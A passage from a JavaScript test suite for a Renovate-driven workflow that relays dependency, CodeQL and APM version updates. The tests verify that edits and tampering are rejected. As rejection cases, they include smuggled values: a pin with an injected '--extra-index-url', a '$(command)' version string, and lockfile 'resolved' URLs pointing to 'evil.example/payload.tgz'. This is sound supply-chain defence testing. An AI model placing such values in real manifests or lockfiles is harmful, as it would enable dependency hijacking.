      author: { name: 'github-actions[bot]', email: '41898282+github-actions[bot]@users.noreply.github.com' },
    } },
    { route: 'git/refs/heads/renovate%2Fframework', method: 'PATCH', body: { sha: commitSha, force: false } },
  ]);
});

test('an invalid blob response stops subsequent uploads and publication', async (t) => {
  const writes = [];
  const { base, head, mock } = publicationFixture(t, (route) => {
    writes.push(route);
    return { sha: '../invalid-sha' };
  });
  markPendingUpdates(base, head);
  await assert.rejects(publish('synthetic-test-token'), /full Git SHA/);
  assert.deepEqual(writes, ['git/blobs']);
  assert.equal(mock.mock.callCount(), 6);
});

const apmPinPath = 'scripts/apm-version.txt';
const apmLockPath = 'apm.lock.yaml';
const refreshedApmLock = 'lockfile_version: \'4\'\napm_version: 0.38.1\ndependencies: []\n';

function apmFixture(t, onWrite = (route) => assert.fail(`Unexpected write: ${route}`)) {
  const blobs = new Map();
  const fixture = publicationFixture(t, (route, options) => {
    if (options.method !== 'GET') return onWrite(route, JSON.parse(options.body));
    const content = blobs.get(route.slice('git/blobs/'.length));
    assert.ok(content, route);
    return { encoding: 'base64', content: Buffer.from(content).toString('base64') };
  });
  const { base, head, state } = fixture;
  for (const [file, entry] of base) head.set(file, entry);
  const add = (tree, file, content, mode = '100644') => {
    const sha = gitBlobSha(content);
    blobs.set(sha, content);
    tree.set(file, { mode, sha, type: 'blob' });
  };
  add(base, apmPinPath, '0.37.0\n');
  add(base, apmLockPath, refreshedApmLock.replace('0.38.1', '0.37.0'));
  head.set(apmLockPath, base.get(apmLockPath));
  add(head, apmPinPath, '0.38.1\r\n');
  const output = path.join(process.env.RUNNER_TEMP, 'output');
  const settings = { GITHUB_OUTPUT: output, APM_GENERATED_LOCK: Buffer.from(refreshedApmLock).toString('base64'),
    APM_GENERATED_HEAD_SHA: state.headSha };
  for (const [name, value] of Object.entries(settings)) {
    const previous = process.env[name];
    process.env[name] = value;
    t.after(() => {
      if (previous === undefined) delete process.env[name];
      else process.env[name] = previous;
    });
  }
  const event = { number: state.number, pull_request: { base: { sha: state.baseSha } } };
  return { ...fixture, output, change: (file, content, mode) => add(head, file, content, mode),
    prepareApm: () => prepare(event, 'synthetic-test-token', 'apm') };
}

test('only the APM CLI pin gets the APM relay label and remains manual to merge', () => {
  const rules = config.packageRules.filter((rule) => rule.addLabels?.includes('apm-version'));
  assert.equal(rules.length, 1);
  assert.deepEqual(rules[0].matchManagers, ['custom.regex']);
  assert.deepEqual(rules[0].matchFileNames, [apmPinPath]);
  assert.deepEqual(rules[0].matchPackageNames, ['apm-cli']);
  assert.equal(rules[0].automerge, false);
});

test('APM relay publishes only the generated lockfile and a repeat publication is a no-op', async (t) => {
  const writes = [];
  const { state, headTreeSha, change, prepareApm, output } = apmFixture(t, (route, body) => {
    writes.push({ route, body });
    return { sha: 'f'.repeat(40) };
  });
  await prepareApm();
  // headSha is a fixture hex SHA.
  // nosemgrep: javascript.lang.security.audit.detect-non-literal-regexp.detect-non-literal-regexp
  assert.match(readFileSync(output, 'utf8'), new RegExp(`apm_version=0\\.38\\.1\\nhead_sha=${state.headSha}\\n`));
  await publish('synthetic-test-token');
  assert.deepEqual(writes.map(({ route }) => route), ['git/blobs', 'git/trees', 'git/commits', 'git/refs/heads/renovate%2Fframework']);
  assert.deepEqual(writes[0].body, { encoding: 'base64', content: Buffer.from(refreshedApmLock).toString('base64') });
  assert.deepEqual(writes[1].body, { base_tree: headTreeSha, tree: [
    { path: apmLockPath, mode: '100644', type: 'blob', sha: 'f'.repeat(40) },
  ] });
  assert.deepEqual(writes[2].body.parents, [state.headSha]);
  assert.equal(writes[3].body.force, false);
  change(apmLockPath, refreshedApmLock);
  await prepareApm();
  await publish('synthetic-test-token');
  assert.equal(writes.length, 4);
});

test('APM preparation rejects source edits, pin injection, and changed file modes', async (t) => {
  const { base, head, change, prepareApm, output } = apmFixture(t);
  change('scripts/upgrade-apm.py', 'edited source');
  await assert.rejects(prepareApm(), /Unexpected file/);
  head.delete('scripts/upgrade-apm.py');
  change(apmLockPath, 'redirected lock', '120000');
  await assert.rejects(prepareApm(), /unchanged regular file mode/);
  head.set(apmLockPath, base.get(apmLockPath));
  for (const version of ['0.38.1\nhead_sha=injected', '0.38.1rc1', '0.38.1\n\n', '0.38.1 --extra-index-url=example.org']) {
    change(apmPinPath, version);
    await assert.rejects(prepareApm(), /exactly one stable APM CLI version/);
  }
  assert.equal(existsSync(output), false);
});

test('APM publication rejects stale, malformed, or conflicting lockfile handoffs before writes', async (t) => {
  const { state, change, prepareApm, mock } = apmFixture(t);
  process.env.APM_GENERATED_HEAD_SHA = 'e'.repeat(40);
  await assert.rejects(prepareApm(), /PR head changed after APM generation/);
  assert.equal(mock.mock.callCount(), 1);
  process.env.APM_GENERATED_HEAD_SHA = state.headSha;
  await prepareApm();
  process.env.APM_GENERATED_LOCK = 'not base64';
  await assert.rejects(publish('synthetic-test-token'), /Invalid generated APM lockfile encoding/);
  process.env.APM_GENERATED_LOCK = Buffer.from(refreshedApmLock.replace('0.38.1', '0.37.0')).toString('base64');
  await assert.rejects(publish('synthetic-test-token'), /does not match the proposed CLI version/);
  process.env.APM_GENERATED_LOCK = Buffer.from(refreshedApmLock).toString('base64');
  change(apmLockPath, 'manually edited lockfile');
  await assert.rejects(publish('synthetic-test-token'), /Refusing to overwrite a PR edit/);
});

test('Sonar version publication refuses unrelated PR edits to scanner scope or encoding', () => {
  const file = '.sonarcloud.properties';
  const original = 'sonar.python.version=3.13\nsonar.sourceEncoding=UTF-8\n';
  const content = original.replace('3.13', '3.14');
  const base = blobEntries([[file, original]]);
  const files = [{ file, content }];
  assert.deepEqual(selectGeneratedUpdates(files, base, base), files);
  assert.deepEqual(selectGeneratedUpdates(files, base, blobEntries([[file, content]])), []);
  for (const edited of [`${original}sonar.exclusions=**\n`, original.replace('UTF-8', 'ISO-8859-1')]) {
    assert.throws(() => selectGeneratedUpdates(files, base, blobEntries([[file, edited]])), /overwrite a PR edit/);
  }
});

test('workflow executes only trusted base scripts, keeps credentials scoped, and does not force refs', () => {
  const workflow = readFileSync(resolveRepoPath('.github/workflows/renovate_framework_sync.yml'), 'utf8');
  assert.match(workflow, /pull_request_target:/);
  assert.match(workflow, /persist-credentials: false/);
  assert.doesNotMatch(workflow, /^\s+contents: write/m);
  assert.match(workflow, /RENOVATE_SYNC_TOKEN: \$\{\{ secrets.RENOVATE_SYNC_TOKEN }}/);
  assert.match(workflow, /python -m pip install --require-hashes --only-binary=:all:/);
  assert.match(workflow, /--requirement \.github\/requirements\/lock-compiler\.txt/);
  assert.match(workflow, /--constraint \.github\/requirements\/lock-compiler\.in/);
  assert.doesNotMatch(workflow, /pip install[^\n]*pip-tools==/);
  const compilerLock = readFileSync(resolveRepoPath('.github/requirements/lock-compiler.txt'), 'utf8');
  const requirements = compilerLock.replaceAll(/\\\r?\n[\t ]*/g, ' ').split(/\r?\n/).filter((line) => /^[a-z]/i.test(line));
  assert.ok(requirements.length > 1, 'The compiler lock must include transitive dependencies');
  assert.ok(requirements.every((line) => /^[a-z0-9-]+==\S+ +--hash=sha256:[a-f0-9]{64}(?: |$)/i.test(line)));
  // The python-ci.ps1 Upgrade action moves this pin; check the lock follows its input, not one release.
  const compilerPin = readFileSync(resolveRepoPath('.github/requirements/lock-compiler.in'), 'utf8').match(/^pip-tools==\S+$/m);
  assert.ok(compilerPin, 'lock-compiler.in must pin pip-tools exactly');
  assert.ok(requirements.some((line) => line.startsWith(`${compilerPin[0]} `)), `The compiler lock must resolve ${compilerPin[0]}`);
  const helper = readFileSync(resolveRepoPath('scripts/versions/renovate-framework-sync.mjs'), 'utf8');
  assert.match(helper, /force: false/);
  assert.ok(helper.includes('parents: [state.headSha]'));
  assert.ok(helper.includes(config.gitIgnoredAuthors[0]));
});

const guidePath = 'docs/LINTING_AND_CODE_QUALITY.md';
const codeqlActionPath = '.github/actions/codeql-action/action.yml';
const codeqlLockPath = '.github/actions/codeql-action/bundle-lock.json';
const nextActionSha = 'f'.repeat(40);

test('Renovate routes only the documented action wrappers to guide regeneration', () => {
  const rules = config.packageRules.filter((rule) => rule.addLabels?.includes('action-docs-version'));
  assert.equal(rules.length, 1);
  assert.deepEqual(rules[0].matchManagers, ['github-actions']);
  assert.deepEqual(rules[0].matchDepTypes, ['action']);
  assert.deepEqual(rules[0].matchFileNames, documentedActionPaths);
  assert.deepEqual(rules[0].matchPackageNames, ['actions/upload-artifact', 'actions/download-artifact', 'github/codeql-action']);
  assert.deepEqual(config.packageRules.find((rule) => rule.groupName === 'CodeQL action').matchPackageNames, ['github/codeql-action']);
  const workflow = readFileSync(resolveRepoPath('.github/workflows/renovate_framework_sync.yml'), 'utf8');
  assert.match(workflow, /contains\(github.event.pull_request.labels.\*.name, 'action-docs-version'\) \|\|\r?\n/);
  assert.match(workflow, /if: steps\.route\.outputs\.name == 'actions'\s+id: actions_docs[\s\S]*?run: node scripts\/versions\/renovate-framework-sync.mjs prepare-actions/);
  assert.match(workflow, /steps.actions_docs.outputs.changed == 'true' \|\|[\s\S]*?run: node scripts\/versions\/renovate-framework-sync.mjs publish/);
});

function actionGuideFixture(t, onWrite) {
  const blobs = new Map();
  const baseLock = readFileSync(resolveRepoPath(codeqlLockPath), 'utf8');
  const nextLock = JSON.parse(baseLock);
  nextLock.actionSha = nextActionSha;
  nextLock.defaults = { cliVersion: '99.1.2', bundleVersion: 'codeql-bundle-v99.1.2' };
  nextLock.release.tag_name = nextLock.defaults.bundleVersion;
  const defaultsUrl = `https://raw.githubusercontent.com/github/codeql-action/${nextActionSha}/src/defaults.json`;
  const releaseUrl = `https://api.github.com/repos/github/codeql-action/releases/tags/${nextLock.release.tag_name}`;
  const upstreamResponses = new Map([[defaultsUrl, nextLock.defaults], [releaseUrl, nextLock.release]]);
  const upstreamRequests = [];
  const fixture = publicationFixture(t, (route, options) => {
    if (options.method !== 'GET') return onWrite?.(route, JSON.parse(options.body)) ?? assert.fail(route);
    const content = blobs.get(route.slice('git/blobs/'.length));
    assert.ok(content, route);
    return { encoding: 'base64', content: Buffer.from(content).toString('base64') };
  }, (url, options) => {
    assert.equal(options.headers.Accept, 'application/json');
    assert.ok(upstreamResponses.has(url), url);
    upstreamRequests.push(url);
    return upstreamResponses.get(url);
  });
  const { base, head, state } = fixture;
  // Both routes start at the same complete base in this fixture.
  for (const [file, entry] of base) head.set(file, entry);
  const add = (tree, file, content, mode = '100644') => {
    const sha = gitBlobSha(content);
    blobs.set(sha, content);
    tree.set(file, { type: 'blob', mode, sha });
  };
  const wrappers = new Map(documentedActionPaths.map((file) => [file, readFileSync(resolveRepoPath(file), 'utf8')]));
  for (const [file, content] of wrappers) {
    add(base, file, content);
    add(head, file, content);
  }
  add(base, codeqlLockPath, baseLock);
  add(head, codeqlLockPath, baseLock);
  const output = path.join(process.env.RUNNER_TEMP, 'output');
  const originalOutput = process.env.GITHUB_OUTPUT;
  process.env.GITHUB_OUTPUT = output;
  t.after(() => {
    if (originalOutput === undefined) delete process.env.GITHUB_OUTPUT;
    else process.env.GITHUB_OUTPUT = originalOutput;
  });
  const event = { number: state.number, pull_request: { base: { sha: state.baseSha } } };
  return { ...fixture, wrappers, output, nextLock, upstreamRequests, defaultsUrl, releaseUrl,
    stateFile: path.join(process.env.RUNNER_TEMP, 'renovate-framework-sync.json'),
    change: (file, content, mode) => add(head, file, content, mode),
    prepare: () => prepare(event, 'synthetic-test-token', 'actions'),
  };
}

function nextActionPin(content, version = 'v99.1.2') {
  return content.replaceAll(/@[a-f0-9]{40} # v\d+\.\d+\.\d+/g, `@${nextActionSha} # ${version}`);
}

const generatedByPath = (state) => new Map(state.files.map(({ file, content }) => [file, content]));
const decodeBlob = ({ body }) => Buffer.from(body.content, 'base64').toString('utf8');

test('the checked-in CodeQL bundle lock uses the format the relay publishes', () => {
  const live = readFileSync(resolveRepoPath(codeqlLockPath), 'utf8');
  assert.equal(formatCodeqlBundleLock(JSON.parse(live)), live);
});

for (const file of documentedActionPaths) {
  test(`Renovate regenerates the guide for an isolated bump to ${file}`, async (t) => {
    const { wrappers, change, prepare: prepareGuide, output, stateFile, nextLock, upstreamRequests, defaultsUrl, releaseUrl } = actionGuideFixture(t);
    const original = wrappers.get(file);
    change(file, nextActionPin(original));
    await prepareGuide();
    assert.match(readFileSync(output, 'utf8'), /^changed=true\r?\npython_locks=false/m);
    const state = JSON.parse(readFileSync(stateFile, 'utf8'));
    assert.deepEqual(state.changed, [file]);
    const files = generatedByPath(state);
    const guide = files.get(guidePath);
    if (file === codeqlActionPath) {
      // Renovate never touches the lock; the relay derives it from upstream metadata.
      assert.deepEqual([...files.keys()], [codeqlLockPath, guidePath]);
      assert.equal(files.get(codeqlLockPath), formatCodeqlBundleLock(nextLock));
      const pin = guide.split('\n').find((line) => line.includes('CodeQL Action** is pinned'));
      assert.match(pin, /github\/codeql-action@f{40}` \(v99\.1\.2\)/);
      assert.deepEqual(upstreamRequests, [defaultsUrl, releaseUrl]);
    } else {
      assert.deepEqual([...files.keys()], [guidePath]);
      const action = file.split('/')[2];
      assert.ok(guide.includes(`actions/${action}@v99.1.2`));
      assert.deepEqual(upstreamRequests, []);
    }
    assert.notEqual(guide, readFileSync(resolveRepoPath(guidePath), 'utf8'));
    assert.equal(readFileSync(resolveRepoPath(file), 'utf8'), original);
  });
}

test('a CodeQL pin bump publishes the regenerated lock with the guide and a repeat run is a no-op', async (t) => {
  const writes = [];
  const { wrappers, change, prepare: prepareGuide, headTreeSha, state, stateFile } = actionGuideFixture(t, (route, body) => {
    writes.push({ route, body });
    return { sha: String(writes.length).repeat(40) };
  });
  change(codeqlActionPath, nextActionPin(wrappers.get(codeqlActionPath)));
  await prepareGuide();
  const files = generatedByPath(JSON.parse(readFileSync(stateFile, 'utf8')));
  await publish('synthetic-test-token');
  assert.deepEqual(writes.map(({ route }) => route), ['git/blobs', 'git/blobs', 'git/trees', 'git/commits', 'git/refs/heads/renovate%2Fframework']);
  assert.equal(decodeBlob(writes[0]), files.get(codeqlLockPath));
  assert.equal(decodeBlob(writes[1]), files.get(guidePath));
  assert.deepEqual(writes[2].body, { base_tree: headTreeSha, tree: [
    { path: codeqlLockPath, mode: '100644', type: 'blob', sha: '1'.repeat(40) },
    { path: guidePath, mode: '100644', type: 'blob', sha: '2'.repeat(40) },
  ] });
  assert.equal(writes[3].body.tree, '3'.repeat(40));
  assert.deepEqual(writes[3].body.parents, [state.headSha]);
  assert.deepEqual(writes[4].body, { sha: '4'.repeat(40), force: false });
  // The relay's own commit is accepted unchanged on the next synchronize event.
  change(codeqlLockPath, files.get(codeqlLockPath));
  change(guidePath, files.get(guidePath));
  await prepareGuide();
  await publish('synthetic-test-token');
  assert.equal(writes.length, 5);
});

test('a CodeQL bump that already carries the regenerated lock publishes only the guide', async (t) => {
  const writes = [];
  const { wrappers, change, prepare: prepareGuide, stateFile, nextLock } = actionGuideFixture(t, (route, body) => {
    writes.push({ route, body });
    return { sha: String(writes.length).repeat(40) };
  });
  change(codeqlActionPath, nextActionPin(wrappers.get(codeqlActionPath)));
  change(codeqlLockPath, formatCodeqlBundleLock(nextLock));
  await prepareGuide();
  assert.deepEqual([...generatedByPath(JSON.parse(readFileSync(stateFile, 'utf8'))).keys()], [guidePath]);
  await publish('synthetic-test-token');
  assert.deepEqual(writes[1].body.tree.map(({ path: file }) => file), [guidePath]);
});

test('CodeQL relay rejects unpaired and tampered locks before publication', async (t) => {
  const { base, head, wrappers, change, prepare: prepareGuide, mock, output, stateFile,
    nextLock, upstreamRequests, defaultsUrl, releaseUrl } = actionGuideFixture(t);
  const beforeState = readFileSync(stateFile, 'utf8');
  const lock = formatCodeqlBundleLock(nextLock);
  const [upload] = documentedActionPaths;
  change(codeqlLockPath, lock);
  await assert.rejects(prepareGuide(), /lock change requires a new CodeQL action SHA/);
  // A lock edit beside a valid bump of another documented action is still unpaired.
  change(upload, nextActionPin(wrappers.get(upload)));
  await assert.rejects(prepareGuide(), /lock change requires a new CodeQL action SHA/);
  head.set(upload, base.get(upload));
  change(codeqlActionPath, nextActionPin(wrappers.get(codeqlActionPath)));
  change(codeqlLockPath, lock, '120000');
  await assert.rejects(prepareGuide(), /unchanged regular file mode/);
  assert.deepEqual(upstreamRequests, []);

  for (const content of [
    JSON.stringify(nextLock),
    lock.replaceAll('99.1.2', '99.1.3'),
    lock.replace(nextLock.release.assets[2].digest, `sha256:${'0'.repeat(64)}`),
    formatCodeqlBundleLock({ ...nextLock, actionSha: 'a'.repeat(40) }),
    formatCodeqlBundleLock({ ...nextLock, release: { ...nextLock.release, assets: nextLock.release.assets.slice(1) } }),
    formatCodeqlBundleLock({ ...nextLock, release: { ...nextLock.release, url: 'https://example.invalid/release' } }),
  ]) {
    change(codeqlLockPath, content);
    await assert.rejects(prepareGuide(), /Refusing to overwrite a PR edit to \.github\/actions\/codeql-action\/bundle-lock\.json/);
    assert.deepEqual(upstreamRequests.splice(0), [defaultsUrl, releaseUrl]);
  }
  assert.equal(readFileSync(stateFile, 'utf8'), beforeState);
  assert.equal(existsSync(output), false);
  assert.ok(mock.mock.calls.every(({ arguments: [, options] }) => options.method === 'GET'));
});

test('action guide preparation rejects changes outside the exact pin values before publication', async (t) => {
  const { change, wrappers, prepare: prepareGuide, head, base, mock, output, stateFile } = actionGuideFixture(t);
  const [upload, , codeql] = documentedActionPaths;
  const original = wrappers.get(upload);
  const bumped = nextActionPin(original);
  const beforeState = readFileSync(stateFile, 'utf8');
  for (const [file, content, error, mode] of [
    ['.github/workflows/qodana_code_quality.yml', 'unrelated workflow edit', /Unexpected file/],
    ['docs/LINTING_AND_CODE_QUALITY.template.md', 'template edit', /Unexpected file/],
    [upload, bumped, /unchanged regular file mode/, '120000'],
    [upload, bumped.replace('default: artifact', 'default: changed'), /only the documented action pins/],
    [upload, bumped.replace('actions/upload-artifact@', 'actions/download-artifact@'), /only the documented action pins/],
    [upload, bumped.replace('f'.repeat(40), 'main'), /Expected a SHA pin/],
    [upload, nextActionPin(original, 'latest'), /Expected a SHA pin/],
    [codeql, wrappers.get(codeql).replace(/@[a-f0-9]{40} # v\d+\.\d+\.\d+/, `@${nextActionSha} # v99.1.2`), /CodeQL action pins must agree/],
    [guidePath, 'unrelated guide edit', /Refusing to overwrite/],
  ]) {
    change(upload, bumped);
    change(file, content, mode);
    await assert.rejects(prepareGuide(), error);
    if (base.has(file)) head.set(file, base.get(file));
    else head.delete(file);
    assert.equal(readFileSync(stateFile, 'utf8'), beforeState);
    assert.equal(existsSync(output), false);
  }
  assert.ok(mock.mock.calls.every(({ arguments: [, options] }) => options.method === 'GET'));
});


test('npm relay accepts stable dependency-only updates and requires a matching lock root', () => {
  const original = JSON.parse(readFileSync(resolveRepoPath('utils/nextjs-dash/package.json'), 'utf8'));
  const proposed = structuredClone(original);
  proposed.dependencies.next = '99.1.2';
  const lock = { name: proposed.name, version: proposed.version, lockfileVersion: 3, packages: { '': proposed } };
  const validate = (manifest = proposed, proposedLock = lock) => validateNextjsChange(
    JSON.stringify(original), JSON.stringify(manifest), JSON.stringify(proposedLock), JSON.stringify(lock));
  assert.deepEqual(validate(), ['NEXTJS_VERSION']);
  assert.deepEqual(validateNextjsChange(JSON.stringify(original), JSON.stringify(original),
    JSON.stringify({ ...lock, packages: { '': original } }),
    JSON.stringify({ ...lock, packages: { '': original } })), []);
  for (const edit of [
    (value) => { value.scripts.build = 'malicious command'; },
    (value) => { value.packageManager = 'npm@99.0.0'; },
    (value) => { value.dependencies.newPackage = '1.0.0'; },
    (value) => { delete value.dependencies.react; },
    ...['file:../evil', 'https://evil.example/x', '1.0.0\n', '$(command)', 'latest'].map(
      (version) => (value) => { value.dependencies.next = version; }),
  ]) {
    const invalid = structuredClone(proposed);
    edit(invalid);
    assert.throws(() => validate(invalid), /Only existing|stable npm/);
  }
  assert.throws(() => validate(proposed, { ...lock, packages: { '': original } }), /Lockfile root/);
  assert.throws(() => validate(proposed, { ...lock, lockfileVersion: 2 }), /dashboard npm lockfile/);
});

test('npm relay detects each documented pin, combined changes, and unrelated dependency no-ops', () => {
  const original = JSON.parse(readFileSync(resolveRepoPath('utils/nextjs-dash/package.json'), 'utf8'));
  const validate = (proposed) => {
    const lock = JSON.stringify({ name: proposed.name, version: proposed.version, lockfileVersion: 3, packages: { '': proposed } });
    return validateNextjsChange(JSON.stringify(original), JSON.stringify(proposed), lock, lock);
  };
  const combined = structuredClone(original);
  for (const [key, section, name] of dashboardPackageVersions) {
    const proposed = structuredClone(original);
    proposed[section][name] = '99.1.2';
    combined[section][name] = proposed[section][name];
    assert.deepEqual(validate(proposed), [key], name);
    proposed[section][name] = '^99.1.2';
    assert.throws(() => validate(proposed), /stable npm|stable exact/, name);
  }
  assert.deepEqual(validate(combined), dashboardPackageVersions.map(([key]) => key));
  const unrelated = structuredClone(original);
  unrelated.dependencies['@emotion/react'] = '99.1.2';
  assert.deepEqual(validate(unrelated), []);
});

test('Next.js route allows only its manifests and generated docs/tags, never env or source edits', () => {
  const paths = generatedNextjsPaths();
  assert.ok(paths.includes('compose/utils.yml'));
  assert.ok(paths.some((file) => file.startsWith('.run/')));
  assert.ok(paths.includes('utils/nextjs-dash/README.md'));
  for (const file of ['docs/TESTING.md', 'docs/LINTING_AND_CODE_QUALITY.md']) {
    assert.ok(paths.includes(file), file);
  }
  const allowed = new Set(['utils/nextjs-dash/package.json', 'utils/nextjs-dash/package-lock.json', ...paths]);
  for (const file of ['compose/.env', 'scripts/tool.mjs', 'utils/nextjs-dash/app/page.tsx', '.github/workflows/framework_versions.yml']) {
    const base = blobEntries([[file, 'original']]);
    const head = blobEntries([[file, 'changed']]);
    assert.throws(() => validateFrameworkTree(base, head, allowed), /Unexpected file/);
  }
  const configRule = config.packageRules.find(({ addLabels }) => addLabels?.includes('nextjs-version'));
  assert.deepEqual(configRule.matchManagers, ['npm']);
  assert.deepEqual(configRule.matchFileNames, ['utils/nextjs-dash/package.json']);
  assert.deepEqual(configRule.matchPackageNames, dashboardPackageVersions.map(([_key, _section, name]) => name));
});

test('Next.js publication ignores unrelated pending framework outputs', async (t) => {
  const { state, mock } = publicationFixture(t);
  state.route = 'nextjs';
  state.changed = ['NEXTJS_VERSION'];
  writeFileSync(path.join(process.env.RUNNER_TEMP, 'renovate-framework-sync.json'), JSON.stringify(state));
  await publish('synthetic-test-token');
  assert.equal(mock.mock.callCount(), 5);
});


test('npm preparation rejects script changes before materializing PR data or issuing writes', async (t) => {
  const blobs = new Map();
  const { state, base, head, mock } = publicationFixture(t, (route, options) => {
    assert.equal(options.method, 'GET');
    const content = blobs.get(route.slice('git/blobs/'.length));
    assert.ok(content, route);
    return { encoding: 'base64', content: Buffer.from(content).toString('base64') };
  });
  for (const [file, entry] of head) base.set(file, entry);
  const add = (tree, file, content) => {
    const sha = gitBlobSha(content);
    blobs.set(sha, content);
    tree.set(file, { type: 'blob', mode: '100644', sha });
  };
  for (const tree of [base, head]) add(tree, 'compose/.env', env);
  const file = 'utils/nextjs-dash/package.json';
  const original = readFileSync(resolveRepoPath(file), 'utf8');
  const proposed = JSON.parse(original);
  proposed.dependencies.next = '99.1.2';
  proposed.scripts.build = 'malicious command';
  add(base, file, original);
  add(base, 'utils/nextjs-dash/package-lock.json', readFileSync(resolveRepoPath('utils/nextjs-dash/package-lock.json'), 'utf8'));
  add(head, file, JSON.stringify(proposed));
  add(head, 'utils/nextjs-dash/package-lock.json', JSON.stringify({
    name: proposed.name, version: proposed.version, lockfileVersion: 3, packages: { '': proposed },
  }));
  await assert.rejects(prepare({ number: state.number, pull_request: { base: { sha: state.baseSha } } },
    'synthetic-test-token', 'nextjs'), /Only existing npm/);
  assert.equal(readFileSync(resolveRepoPath(file), 'utf8'), original);
  assert.ok(mock.mock.calls.every(({ arguments: [, options] }) => options.method === 'GET'));
});

test('complete npm lock validation rejects transitive tampering and missing independent evidence', () => {
  const manifest = readFileSync(resolveRepoPath('utils/nextjs-dash/package.json'), 'utf8');
  const trusted = readFileSync(resolveRepoPath('utils/nextjs-dash/package-lock.json'), 'utf8');
  const packagePath = 'node_modules/react';
  const validate = (lock, expected = trusted) => validateNextjsChange(manifest, manifest, JSON.stringify(lock), expected);
  const edits = [
    (lock) => { lock.packages[packagePath].resolved = 'https://evil.example/payload.tgz'; },
    (lock) => { lock.packages[packagePath].resolved = 'https://registry.npmjs.org/other/-/other-1.0.0.tgz'; },
    (lock) => { lock.packages[packagePath].integrity = 'sha512-attacker'; },
    (lock) => { lock.packages[packagePath].version = '99.1.2'; },
    (lock) => { delete lock.packages[packagePath]; },
    (lock) => { lock.packages['node_modules/extra'] = { version: '1.0.0' }; },
    (lock) => { lock.packages[packagePath] = { resolved: '../payload', link: true }; },
    (lock) => { lock.packages[packagePath].dependencies = { extra: '1.0.0' }; },
    (lock) => { lock.dependencies = { extra: { version: '1.0.0' } }; },
  ];
  for (const edit of edits) {
    const lock = JSON.parse(trusted);
    edit(lock);
    assert.throws(() => validate(lock), /Complete lockfile/);
  }
  assert.throws(() => validate(JSON.parse(trusted), null), /Complete lockfile/);
  // Formatting and object key order are not security-relevant differences.
  const reordered = Object.fromEntries(Object.entries(JSON.parse(trusted)).reverse());
  assert.deepEqual(validate(reordered), []);
});

test('lock regeneration runs real npm without installing dependencies or executing scripts', (t) => {
  const manifest = JSON.stringify({ name: 'relay-fixture', version: '1.0.0',
    scripts: { preinstall: 'node -e "require(\'fs\').writeFileSync(\'script-ran\', \'unsafe\')"' } });
  const lock = JSON.stringify({ name: 'relay-fixture', version: '1.0.0', lockfileVersion: 3,
    requires: true, packages: { '': { name: 'relay-fixture', version: '1.0.0', hasInstallScript: true } } });
  const spawn = childProcess.spawnSync;
  t.mock.method(childProcess, 'spawnSync', (...args) => {
    const result = spawn(...args);
    assert.equal(existsSync(path.join(args[2].cwd, 'script-ran')), false);
    assert.equal(existsSync(path.join(args[2].cwd, 'node_modules')), false);
    return result;
  });
  const result = JSON.parse(regenerateNextjsLock(manifest, lock));
  assert.equal(result.name, 'relay-fixture');
  assert.equal(result.lockfileVersion, 3);
});

test('npm regeneration isolates input/config/credentials and fails closed on tool failure', (t) => {
  const baseLock = '{"trusted":"base"}';
  const manifest = '{"name":"fixture"}';
  let directory;
  const mock = t.mock.method(childProcess, 'spawnSync', (executable, args, options) => {
    directory = options.cwd;
    assert.equal(executable, process.execPath);
    assert.equal(options.shell, false);
    assert.equal(options.timeout, 300_000);
    for (const flag of ['--package-lock-only', '--ignore-scripts', '--no-audit', '--no-fund',
      '--registry=https://registry.npmjs.org/']) assert.ok(args.includes(flag));
    assert.equal(readFileSync(path.join(directory, 'package-lock.json'), 'utf8'), baseLock);
    assert.equal(readFileSync(path.join(directory, 'package.json'), 'utf8'), manifest);
    assert.equal(readFileSync(path.join(directory, 'user.npmrc'), 'utf8'), '');
    assert.equal(readFileSync(path.join(directory, 'global.npmrc'), 'utf8'), '');
    assert.equal(options.env.GH_TOKEN, undefined);
    assert.equal(options.env.RENOVATE_SYNC_TOKEN, undefined);
    assert.equal(options.env.NPM_CONFIG_USERCONFIG, undefined);
    assert.equal(existsSync(path.join(directory, 'node_modules')), false);
    return { status: 1 };
  });
  assert.throws(() => regenerateNextjsLock(manifest, baseLock), /regeneration failed/);
  assert.equal(mock.mock.callCount(), 1);
  assert.equal(existsSync(directory), false);
});

test('npm regeneration rejects a mismatched packageManager pin before launching npm', (t) => {
  const mock = t.mock.method(childProcess, 'spawnSync', () => assert.fail('Mismatched npm must not run'));
  const manifest = JSON.stringify({ name: 'fixture', packageManager: 'npm@0.0.0' });
  assert.throws(() => regenerateNextjsLock(manifest, '{}'), /Trusted npm version must match/);
  assert.equal(mock.mock.callCount(), 0);
});

test('npm preparation rejects a tampered full lock before state/output/writes and accepts its trusted control', async (t) => {
  const blobs = new Map();
  const { state, base, head, mock } = publicationFixture(t, (route, options) => {
    assert.equal(options.method, 'GET');
    const content = blobs.get(route.slice('git/blobs/'.length));
    assert.ok(content, route);
    return { encoding: 'base64', content: Buffer.from(content).toString('base64') };
  });
  base.clear();
  head.clear();
  const add = (tree, file, content) => {
    const sha = gitBlobSha(content);
    blobs.set(sha, content);
    tree.set(file, { type: 'blob', mode: '100644', sha });
  };
  const originalManifest = readFileSync(resolveRepoPath('utils/nextjs-dash/package.json'), 'utf8');
  const fixtureManifest = JSON.parse(originalManifest);
  // npm is mocked here: test lock validation independently of the runner's npm
  // version. The packageManager mismatch guard is exercised separately above.
  delete fixtureManifest.packageManager;
  const manifest = JSON.stringify(fixtureManifest);
  const trusted = readFileSync(resolveRepoPath('utils/nextjs-dash/package-lock.json'), 'utf8');
  for (const tree of [base, head]) {
    add(tree, 'compose/.env', env);
    add(tree, 'utils/nextjs-dash/package.json', manifest);
    add(tree, 'utils/nextjs-dash/package-lock.json', trusted);
  }
  const tampered = JSON.parse(trusted);
  tampered.packages['node_modules/react'].resolved = 'https://evil.example/payload.tgz';
  add(head, 'utils/nextjs-dash/package-lock.json', JSON.stringify(tampered));
  const npm = t.mock.method(childProcess, 'spawnSync', (_executable, _args, options) => {
    assert.deepEqual(JSON.parse(readFileSync(path.join(options.cwd, 'package-lock.json'), 'utf8')), JSON.parse(trusted));
    return { status: 0 }; // Unchanged manifest: trusted base lock is the expected result.
  });
  const stateFile = path.join(process.env.RUNNER_TEMP, 'renovate-framework-sync.json');
  const beforeState = readFileSync(stateFile, 'utf8');
  const output = path.join(process.env.RUNNER_TEMP, 'output');
  const originalOutput = process.env.GITHUB_OUTPUT;
  process.env.GITHUB_OUTPUT = output;
  t.after(() => {
    if (originalOutput === undefined) delete process.env.GITHUB_OUTPUT;
    else process.env.GITHUB_OUTPUT = originalOutput;
  });
  const event = { number: state.number, pull_request: { base: { sha: state.baseSha } } };
